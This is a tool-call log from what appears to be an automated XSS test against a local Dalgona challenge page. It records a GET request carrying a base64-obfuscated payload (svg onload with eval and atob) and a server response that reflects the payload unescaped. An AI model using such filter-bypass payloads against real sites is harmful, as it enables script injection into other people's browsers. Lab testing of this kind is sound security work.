# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: test_eval_atob_bypass
- **Call ID**: 3JJ77cfd7RiHU0CmE5JSgNqKAeX

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: name=<svg onload=eval(atob('YWxlcnQoJ1hTUycp'))>
redirect-times: 3
show-request: "no"
timeout: 10
url: http://127.0.0.1:32861/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32861/page)
[info] request packet (241 bytes):
GET /page?name=%3Csvg+onload%3Deval%28atob%28%27YWxlcnQoJ1hTUycp%27%29%29%3E HTTP/1.1
Host: 127.0.0.1:32861
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32861 is open
[info] dns: 133ns, connect: 220.002µs, server: 200.819157ms, total: 202.569965ms
[info] response: HTTP/1.0 200 OK (body size: 932)
[info] response packet [size:1108] saved to /home/djx/yakit-projects/temp/http-response-2100018017.txt
[info] response packet (1108 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Fri, 04 Dec 2026 06:25:51 GMT
Content-Length: 932


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss4.css">
            <title>Dalgona - Circle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_circle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." > <svg onload=eval(atob('YWxlcnQoJ1hTUycp'))>>
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
